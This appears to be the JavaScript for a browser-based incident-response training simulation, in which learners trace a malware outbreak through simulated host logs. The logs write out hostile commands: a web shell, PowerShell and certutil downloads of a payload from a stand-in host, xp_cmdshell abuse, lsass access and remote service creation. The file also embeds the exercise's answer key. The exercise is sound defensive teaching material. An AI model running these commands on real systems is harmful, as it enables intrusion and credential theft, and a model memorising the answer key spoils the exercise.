// Simulation 3 logic. Render into the #sim element.
const stage = document.getElementById("sim");

// Log lines are [time, source, message]. All times are 2026-09-28, local time.
const HOSTS = [
  {
    id: "fw",
    name: "FW01",
    icon: "firewall",
    ip: "10.0.0.1",
    role: "Perimeter firewall. Routes between the internet and all three subnets. Traffic inside a subnet does not pass through it.",
    x: 170,
    y: 173,
    logs: [
      ["01:00:03", "filter", "ALLOW 10.0.30.13 -> 10.0.10.0/24, 10.0.20.0/24 tcp/1-1024 (rule: IT-Vuln-Scan) 2,048 sessions"],
      ["01:47:12", "filter", "ALLOW 192.0.2.61 -> 10.0.10.20 tcp/25 (rule: Public-SMTP)"],
      ["02:11:40", "filter", "ALLOW 203.0.113.45 -> 10.0.10.10 tcp/443 (rule: Public-Web)"],
      ["02:15:02", "filter", "ALLOW 10.0.10.10 -> 198.51.100.77 tcp/80 (rule: DMZ-Outbound)"],
      ["02:15:15", "filter", "ALLOW 10.0.10.10 -> 198.51.100.77 tcp/8443 (rule: DMZ-Outbound)"],
      ["02:20:31", "filter", "ALLOW 203.0.113.45 -> 10.0.10.20 tcp/587 (rule: Public-SMTP)"],
      ["02:31:05", "filter", "ALLOW 10.0.10.10 -> 10.0.20.10 tcp/1433 (rule: Web-to-DB)"],
      ["02:32:02", "filter", "ALLOW 10.0.20.10 -> 10.0.10.10 tcp/80 (rule: Internal-to-DMZ)"],
      ["02:32:14", "filter", "ALLOW 10.0.20.10 -> 198.51.100.77 tcp/8443 (rule: Internal-Outbound)"],
      ["02:36:44", "filter", "DENY  10.0.10.10 -> 10.0.20.5 tcp/445 (rule: DMZ-to-Internal-Default)"],
      ["03:06:01", "filter", "ALLOW 10.0.20.20 -> 198.51.100.77 tcp/8443 (rule: Internal-Outbound)"],
      ["08:20:14", "filter", "ALLOW 10.0.30.13 -> 10.0.20.20 tcp/3389 (rule: IT-Admin-RDP)"],
      ["08:32:20", "filter", "ALLOW 10.0.30.12 -> 198.51.100.77 tcp/8443 (rule: Internal-Outbound)"],
      ["08:32:21", "filter", "ALLOW 10.0.30.12 -> 192.0.2.80 tcp/443 (rule: Internal-Outbound)"],
      ["09:02:48", "filter", "ALLOW 10.0.30.11 -> 192.0.2.80 tcp/443 (rule: Internal-Outbound)"],
    ],
  },
  {
    id: "web01",
    name: "WEB01",
    icon: "server",
    ip: "10.0.10.10",
    role: "Public web server (Windows Server, IIS). Hosts the company site and careers portal.",
    answer: "origin",
    x: 375,
    y: 38,
    logs: [
      ["01:00:04", "Firewall", "Inbound port sweep from 10.0.30.13, 1,024 ports in 38s"],
      ["01:58:03", "IIS", "192.0.2.14 GET /index.html 200"],
      ["02:11:40", "IIS", "203.0.113.45 GET /login.aspx 200"],
      ["02:12:05", "IIS", "203.0.113.45 GET /admin/ 403"],
      ["02:13:22", "IIS", "203.0.113.45 POST /careers/upload.aspx 200 (filename=resume.aspx)"],
      ["02:14:09", "IIS", "203.0.113.45 GET /uploads/resume.aspx?cmd=whoami 200"],
      ["02:14:09", "Sysmon", "Process create: cmd.exe /c whoami, parent w3wp.exe, user IIS APPPOOL\\corpweb"],
      ["02:15:02", "Sysmon", "Process create: powershell.exe -c iwr http://198.51.100.77/svcupd.exe -OutFile C:\\ProgramData\\svcupd.exe, parent w3wp.exe"],
      ["02:15:10", "Sysmon", "File created: C:\\ProgramData\\svcupd.exe SHA256=9f2c41d7...e41a"],
      ["02:15:14", "Sysmon", "Process create: C:\\ProgramData\\svcupd.exe, parent powershell.exe"],
      ["02:15:15", "Sysmon", "Network connect: svcupd.exe -> 198.51.100.77:8443"],
      ["02:27:48", "Sysmon", "Process create: cmd.exe /c type C:\\inetpub\\corpweb\\web.config, parent svcupd.exe"],
      ["02:30:19", "Sysmon", "File created: C:\\inetpub\\corpweb\\uploads\\svcupd.exe SHA256=9f2c41d7...e41a"],
      ["02:31:05", "Sysmon", "Network connect: svcupd.exe -> 10.0.20.10:1433"],
      ["02:32:02", "IIS", "10.0.20.10 GET /uploads/svcupd.exe 200"],
      ["02:36:44", "Sysmon", "Network connect: svcupd.exe -> 10.0.20.5:445 (no response)"],
      ["04:00:00", "TaskScheduler", "Task \\Microsoft\\Windows\\WindowsUpdate\\Scheduled Start completed"],
      ["08:51:27", "IIS", "192.0.2.201 GET /careers/ 200"],
    ],
  },
  {
    id: "mail01",
    name: "MAIL01",
    icon: "server",
    ip: "10.0.10.20",
    role: "Mail gateway (Linux, Postfix). Receives and filters inbound email.",
    answer: "clean",
    x: 515,
    y: 38,
    logs: [
      ["01:00:04", "kernel", "iptables: port sweep from 10.0.30.13, 1,024 ports in 41s"],
      ["01:47:12", "postfix/smtpd", "connect from unknown[192.0.2.61]"],
      ["01:47:15", "amavis", "Blocked INFECTED (Trojan.Dropper.Agent) <billing@invoice-portal.example> -> <j.ortiz@corp.example>, quarantine: virus-Xk2r9"],
      ["01:47:15", "postfix/cleanup", "message discarded, not delivered"],
      ["02:20:31", "postfix/smtpd", "warning: unknown[203.0.113.45]: SASL LOGIN authentication failed"],
      ["02:20:44", "postfix/smtpd", "warning: unknown[203.0.113.45]: SASL LOGIN authentication failed"],
      ["02:20:58", "postfix/smtpd", "warning: unknown[203.0.113.45]: SASL LOGIN authentication failed"],
      ["02:21:00", "fail2ban", "Ban 203.0.113.45 (jail: postfix-sasl)"],
      ["06:00:00", "clamscan", "Scheduled scan finished: 48,112 files, 0 infected"],
      ["08:15:37", "postfix/smtp", "delivered: <newsletter@vendor.example> -> <all-staff@corp.example>, status=sent"],
    ],
  },
  {
    id: "dc01",
    name: "DC01",
    icon: "server",
    ip: "10.0.20.5",
    role: "Domain controller (Windows Server). Handles authentication for the CORP domain.",
    answer: "clean",
    x: 375,
    y: 188,
    logs: [
      ["01:00:00", "Security", "4624 Logon: CORP\\svc_backup from 10.0.20.10 (Kerberos)"],
      ["01:00:05", "Firewall", "Inbound port sweep from 10.0.30.13, 1,024 ports in 36s"],
      ["02:58:17", "Security", "4624 Network logon: CORP\\svc_backup from 10.0.20.10 (NTLM)"],
      ["02:58:17", "Security", "5145 Share access check: \\\\DC01\\C$ by CORP\\svc_backup from 10.0.20.10, result DENIED"],
      ["03:05:40", "Security", "4776 Credential validation: CORP\\svc_backup from DB01, success"],
      ["06:00:00", "Defender", "Scheduled scan finished: 0 threats found"],
      ["07:55:12", "Security", "4625 Failed logon: CORP\\m.chen from 10.0.30.11, bad password"],
      ["07:55:49", "Security", "4625 Failed logon: CORP\\m.chen from 10.0.30.11, bad password"],
      ["07:57:03", "Security", "4625 Failed logon: CORP\\m.chen from 10.0.30.11, bad password"],
      ["07:57:03", "Security", "4740 Account locked out: CORP\\m.chen"],
      ["08:05:30", "Security", "4767 Account unlocked: CORP\\m.chen by CORP\\it.admin from 10.0.30.13"],
      ["08:06:11", "Security", "4624 Logon: CORP\\m.chen from 10.0.30.11 (Kerberos)"],
    ],
  },
  {
    id: "db01",
    name: "DB01",
    icon: "db",
    ip: "10.0.20.10",
    role: "Database server (Windows Server, SQL Server). Backend for the public website.",
    answer: "infected",
    x: 515,
    y: 188,
    logs: [
      ["01:00:00", "SQLAgent", "Job 'Nightly-Backup' started as CORP\\svc_backup"],
      ["01:00:05", "Firewall", "Inbound port sweep from 10.0.30.13, 1,024 ports in 37s"],
      ["01:12:20", "SQLAgent", "Job 'Nightly-Backup' succeeded, copied corpdb_0928.bak to \\\\FILE01\\Backups"],
      ["01:58:03", "MSSQL", "Login succeeded for user 'webapp' from 10.0.10.10"],
      ["02:31:06", "MSSQL", "Login succeeded for user 'webapp' from 10.0.10.10"],
      ["02:31:40", "MSSQL", "Configuration option 'xp_cmdshell' changed from 0 to 1 by 'webapp'"],
      ["02:32:02", "Sysmon", "Process create: cmd.exe /c certutil -urlcache -f http://10.0.10.10/uploads/svcupd.exe C:\\ProgramData\\svcupd.exe, parent sqlservr.exe"],
      ["02:32:09", "Sysmon", "File created: C:\\ProgramData\\svcupd.exe SHA256=9f2c41d7...e41a"],
      ["02:32:11", "Defender", "Threat detected: Backdoor:Win64/Svcupd.A in C:\\ProgramData\\svcupd.exe. Action: quarantine FAILED (file in use)"],
      ["02:32:12", "Sysmon", "Process create: C:\\ProgramData\\svcupd.exe, user NT SERVICE\\MSSQLSERVER"],
      ["02:32:14", "Sysmon", "Network connect: svcupd.exe -> 198.51.100.77:8443"],
      ["02:44:30", "Sysmon", "Process access: svcupd.exe opened lsass.exe (GrantedAccess 0x1010)"],
      ["02:58:17", "Sysmon", "Process create: net use \\\\10.0.20.5\\C$ /user:CORP\\svc_backup, parent svcupd.exe (exit code 5, access denied)"],
      ["03:05:41", "Sysmon", "Process create: cmd.exe /c copy C:\\ProgramData\\svcupd.exe \\\\FILE01\\ADMIN$\\svcupd.exe, parent svcupd.exe"],
      ["03:05:55", "Sysmon", "Process create: sc.exe \\\\FILE01 create SvcUpd binPath= C:\\Windows\\svcupd.exe start= auto, parent svcupd.exe"],
    ],
  },
  {
    id: "file01",
    name: "FILE01",
    icon: "server",
    ip: "10.0.20.20",
    role: "File server (Windows Server). Hosts the Public and Backups shares.",
    answer: "infected",
    x: 655,
    y: 188,
    logs: [
      ["01:00:05", "Firewall", "Inbound port sweep from 10.0.30.13, 1,024 ports in 36s"],
      ["01:12:20", "Security", "5145 Share write: \\\\FILE01\\Backups\\corpdb_0928.bak by CORP\\svc_backup from 10.0.20.10"],
      ["03:05:41", "Security", "5145 Share write: \\\\FILE01\\ADMIN$\\svcupd.exe by CORP\\svc_backup from 10.0.20.10"],
      ["03:05:56", "System", "7045 Service installed: SvcUpd, path C:\\Windows\\svcupd.exe, account LocalSystem"],
      ["03:05:58", "Sysmon", "Process create: C:\\Windows\\svcupd.exe, user NT AUTHORITY\\SYSTEM, SHA256=9f2c41d7...e41a"],
      ["03:06:01", "Sysmon", "Network connect: svcupd.exe -> 198.51.100.77:8443"],
      ["03:19:22", "Sysmon", "File created: C:\\Shares\\Public\\Staff_Bonus_2026.pdf.exe by svcupd.exe, SHA256=9f2c41d7...e41a"],
      ["08:20:15", "Security", "4624 RemoteInteractive logon: CORP\\it.admin from 10.0.30.13"],
      ["08:24:02", "Security", "4634 Logoff: CORP\\it.admin"],
      ["08:32:10", "Security", "5145 Share read: \\\\FILE01\\Public\\Staff_Bonus_2026.pdf.exe by CORP\\r.patel from 10.0.30.12"],
      ["08:47:33", "Security", "5145 Share read: \\\\FILE01\\Public\\Staff_Bonus_2026.pdf.exe by CORP\\m.chen from 10.0.30.11"],
    ],
  },
  {
    id: "hr01",
    name: "WS-HR-01",
    icon: "workstation",
    ip: "10.0.30.11",
    role: "HR workstation (Windows 11). Assigned to m.chen.",
    answer: "clean",
    x: 375,
    y: 338,
    logs: [
      ["01:00:06", "Firewall", "Inbound port sweep from 10.0.30.13, 1,024 ports in 35s"],
      ["07:55:12", "Security", "4625 Failed logon: CORP\\m.chen, bad password"],
      ["07:55:49", "Security", "4625 Failed logon: CORP\\m.chen, bad password"],
      ["07:57:03", "Security", "4625 Failed logon: CORP\\m.chen, account locked out"],
      ["08:06:11", "Security", "4624 Interactive logon: CORP\\m.chen"],
      ["08:07:40", "Defender", "Security intelligence updated to 1.419.212.0"],
      ["08:47:33", "Sysmon", "File open: \\\\FILE01\\Public\\Staff_Bonus_2026.pdf.exe by explorer.exe, user CORP\\m.chen"],
      ["08:47:34", "Defender", "Threat detected: Backdoor:Win64/Svcupd.A in \\\\FILE01\\Public\\Staff_Bonus_2026.pdf.exe. Action: blocked before execution, quarantined"],
      ["08:47:40", "Defender", "Remediation complete, no further action required"],
      ["09:02:48", "Sysmon", "Network connect: msedge.exe -> 192.0.2.80:443"],
    ],
  },
  {
    id: "fin02",
    name: "WS-FIN-02",
    icon: "workstation",
    ip: "10.0.30.12",
    role: "Finance workstation (Windows 11). Assigned to r.patel.",
    answer: "infected",
    x: 515,
    y: 338,
    logs: [
      ["01:00:06", "Firewall", "Inbound port sweep from 10.0.30.13, 1,024 ports in 35s"],
      ["08:02:19", "Security", "4624 Interactive logon: CORP\\r.patel"],
      ["08:03:02", "Defender", "Security intelligence update failed (0x80072ee2). Current version 1.415.88.0, 29 days old"],
      ["08:32:10", "Sysmon", "File open: \\\\FILE01\\Public\\Staff_Bonus_2026.pdf.exe by explorer.exe, user CORP\\r.patel"],
      ["08:32:12", "Sysmon", "Process create: \\\\FILE01\\Public\\Staff_Bonus_2026.pdf.exe, user CORP\\r.patel, SHA256=9f2c41d7...e41a"],
      ["08:32:15", "Sysmon", "File created: C:\\Users\\r.patel\\AppData\\Roaming\\svcupd.exe SHA256=9f2c41d7...e41a"],
      ["08:32:16", "Sysmon", "Registry value set: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SvcUpd = C:\\Users\\r.patel\\AppData\\Roaming\\svcupd.exe"],
      ["08:32:20", "Sysmon", "Network connect: svcupd.exe -> 198.51.100.77:8443"],
      ["08:32:21", "Sysmon", "Network connect: OUTLOOK.EXE -> 192.0.2.80:443"],
    ],
  },
  {
    id: "it03",
    name: "WS-IT-03",
    icon: "workstation",
    ip: "10.0.30.13",
    role: "IT administrator workstation (Windows 11). Assigned to it.admin.",
    answer: "clean",
    x: 655,
    y: 338,
    logs: [
      ["01:00:00", "TaskScheduler", "Task \\IT\\Weekly-Vuln-Scan started (change ticket CHG-4471, runs every Monday 01:00)"],
      ["01:00:01", "Sysmon", "Process create: C:\\Tools\\nmap\\nmap.exe -sS -p1-1024 10.0.10.0/24 10.0.20.0/24 10.0.30.0/24, user CORP\\svc_scan"],
      ["01:00:02", "Defender", "Threat detected: HackTool:Win32/Nmap (potentially unwanted) in C:\\Tools\\nmap\\nmap.exe. Action: allowed by administrator exclusion"],
      ["01:09:47", "TaskScheduler", "Task \\IT\\Weekly-Vuln-Scan completed, report saved to C:\\Reports\\scan_0928.xml"],
      ["07:48:55", "Security", "4624 Interactive logon: CORP\\it.admin"],
      ["08:05:30", "Sysmon", "Process create: dsa.msc (unlock account m.chen, help desk ticket INC-20931)"],
      ["08:20:14", "Sysmon", "Network connect: mstsc.exe -> 10.0.20.20:3389"],
      ["08:24:02", "Sysmon", "Process terminated: mstsc.exe"],
      ["08:30:00", "Defender", "Quick scan finished: 0 threats found"],
    ],
  },
];

const ZONES = [
  { label: "Screened subnet · 10.0.10.0/24", top: 10 },
  { label: "Server subnet · 10.0.20.0/24", top: 160 },
  { label: "Workstation subnet · 10.0.30.0/24", top: 310 },
];

const TAGS = [
  { id: "clean", text: "Clean" },
  { id: "infected", text: "Infected later" },
  { id: "origin", text: "Origin" },
];

const byId = Object.fromEntries(HOSTS.map((h) => [h.id, h]));
const tagText = Object.fromEntries(TAGS.map((t) => [t.id, t.text]));
const graded = HOSTS.filter((h) => h.answer);

let tags = {}; // host id -> tag id
let current = null; // host whose logs are open
let solved = false;

// Line-art icons, drawn on a 32x32 grid.
const ICONS = {
  internet: '<path d="M9 24a6 6 0 0 1-1-11.9A8 8 0 0 1 23.5 11 6.5 6.5 0 0 1 24 24z"/>',
  firewall: '<rect x="4" y="6" width="24" height="20"/><path d="M4 12.7h24M4 19.3h24M12 6v6.7M20 6v6.7M8 12.7v6.6M16 12.7v6.6M24 12.7v6.6M12 19.3V26M20 19.3V26"/>',
  server: '<rect x="5" y="4" width="22" height="7"/><rect x="5" y="14" width="22" height="7"/><path d="M9 7.500h2M9 17.500h2M16 21v4M8 27h16"/><circle cx="16" cy="27" r="2"/>',
  db: '<ellipse cx="16" cy="8" rx="10" ry="4"/><path d="M6 8v16c0 2.200 4.500 4 10 4s10-1.800 10-4V8M6 16c0 2.200 4.500 4 10 4s10-1.800 10-4"/>',
  workstation: '<rect x="4" y="5" width="24" height="16" rx="1"/><path d="M16 21v5M10 27h12"/>',
};

const icon = (name) => `<svg class="icon" viewBox="0 0 32 32" aria-hidden="true">${ICONS[name]}</svg>`;
const at = (x, y) => `style="left:${x}px;top:${y}px"`;
const esc = (s) => s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");

stage.classList.add("sim3");
stage.innerHTML = `
  <h2>Trace the malware outbreak to its source</h2>
  <p>
    On the morning of 28 September the security team was alerted to malware on the corporate network.
    Click any device on the diagram to read its logs from that day, then work out where the infection
    started and where it spread.
  </p>
  <p>
    Mark every server and workstation as <strong>Origin</strong> (the first host compromised),
    <strong>Infected later</strong> (the malware ran on it afterwards) or <strong>Clean</strong>.
    Exactly one host is the origin. The firewall is a log source only and is not marked.
  </p>
  <h3>Network diagram</h3>
  <div class="net-scroll">
    <div class="net">
      <svg class="links" viewBox="0 0 850 455" aria-hidden="true">
        <path d="M130 215H170M300 215H330M330 80V380M330 80H360M330 215H360M330 380H360"/>
      </svg>
      ${ZONES.map((z) => `<div class="zone" style="left:360px;top:${z.top}px;width:440px;height:130px"><span>${z.label}</span></div>`).join("")}
      <div class="node" ${at(0, 173)}>${icon("internet")}<span>Internet</span></div>
      ${HOSTS.map((h) => `<button type="button" class="node host" data-host="${h.id}" ${at(h.x, h.y)}></button>`).join("")}
    </div>
  </div>
  <div id="panel" class="panel"></div>
  <div class="actions">
    <button id="submit" type="button">Submit</button>
    <button id="reset" type="button" class="secondary">Reset</button>
  </div>
  <p id="feedback" class="feedback" role="status"></p>
`;

const hostEls = [...stage.querySelectorAll(".host")];
const panelEl = document.getElementById("panel");
const feedbackEl = document.getElementById("feedback");

function setTag(id, tag) {
  if (tags[id] === tag) {
    delete tags[id];
  } else {
    // Only one host can be the origin, so picking a new one clears the old.
    if (tag === "origin") {
      for (const other of Object.keys(tags)) if (tags[other] === "origin") delete tags[other];
    }
    tags[id] = tag;
  }
  showFeedback("", "");
  render();
}

function renderPanel() {
  const h = byId[current];
  if (!h) {
    panelEl.innerHTML = '<p class="placeholder">Click a device on the diagram to view its logs.</p>';
    return;
  }
  const tagRow = h.answer
    ? `<div class="tag-row">
        <span>Mark as:</span>
        ${TAGS.map(
          (t) =>
            `<button type="button" class="tag-btn ${t.id}" data-tag="${t.id}" aria-pressed="${tags[h.id] === t.id}" ${solved ? "disabled" : ""}>${t.text}</button>`
        ).join("")}
      </div>`
    : "";
  panelEl.innerHTML = `
    <div class="panel-head">
      <h3>${h.name} <span>${h.ip}</span></h3>
      <p>${h.role}</p>
    </div>
    ${tagRow}
    <div class="log-scroll" tabindex="0" aria-label="Logs for ${h.name}">
      <table class="log">
        <tbody>
          ${h.logs.map(([time, source, msg]) => `<tr><td>${time}</td><td>${esc(source)}</td><td>${esc(msg)}</td></tr>`).join("")}
        </tbody>
      </table>
    </div>
  `;
  for (const btn of panelEl.querySelectorAll(".tag-btn")) {
    btn.addEventListener("click", () => setTag(h.id, btn.dataset.tag));
  }
}

function render() {
  for (const el of hostEls) {
    const h = byId[el.dataset.host];
    const tag = tags[h.id];
    el.innerHTML = `${icon(h.icon)}<span>${h.name}</span>${tag ? `<span class="badge ${tag}">${tagText[tag]}</span>` : ""}`;
    el.classList.toggle("selected", h.id === current);
    el.classList.toggle("good", solved && !!h.answer && tag === h.answer);
    el.classList.toggle("bad", solved && !!h.answer && tag !== h.answer);
    el.setAttribute("aria-label", `${h.name}, ${h.ip}${tag ? `, marked ${tagText[tag]}` : ""}`);
  }
  renderPanel();
}

for (const el of hostEls) {
  el.addEventListener("click", () => {
    current = el.dataset.host;
    render();
  });
}

function showFeedback(text, kind) {
  feedbackEl.textContent = text;
  feedbackEl.className = `feedback ${kind}`;
}

// Grading happens only here, once, when the user submits.
document.getElementById("submit").addEventListener("click", () => {
  if (solved) return;
  const unmarked = graded.filter((h) => !tags[h.id]);
  if (unmarked.length) {
    showFeedback(`Mark every host before submitting. Still unmarked: ${unmarked.map((h) => h.name).join(", ")}.`, "error");
    return;
  }
  solved = true;
  const score = graded.filter((h) => tags[h.id] === h.answer).length;
  const perfect = score === graded.length;
  const originOk = tags.web01 === "origin";

  showFeedback(
    `Score: ${score} / ${graded.length} hosts correctly marked. ` +
      (perfect
        ? "The attacker uploaded a web shell to WEB01 at 02:13 and installed svcupd.exe, which used the site's database login to enable xp_cmdshell on DB01. From DB01 it stole the svc_backup credentials and installed itself as a service on FILE01, then planted a fake PDF on the Public share that r.patel ran on WS-FIN-02. WS-HR-01 opened the same file but Defender blocked it, MAIL01 quarantined an unrelated email, DC01 denied the share access, and WS-IT-03 was running an approved scan."
        : `${originOk ? "You found the origin." : "The origin is not correct."} Press Reset to try again.`),
    perfect ? "success" : "error"
  );
  document.getElementById("submit").disabled = true;
  render();
});

document.getElementById("reset").addEventListener("click", () => {
  tags = {};
  current = null;
  solved = false;
  document.getElementById("submit").disabled = false;
  showFeedback("", "");
  render();
});

render();
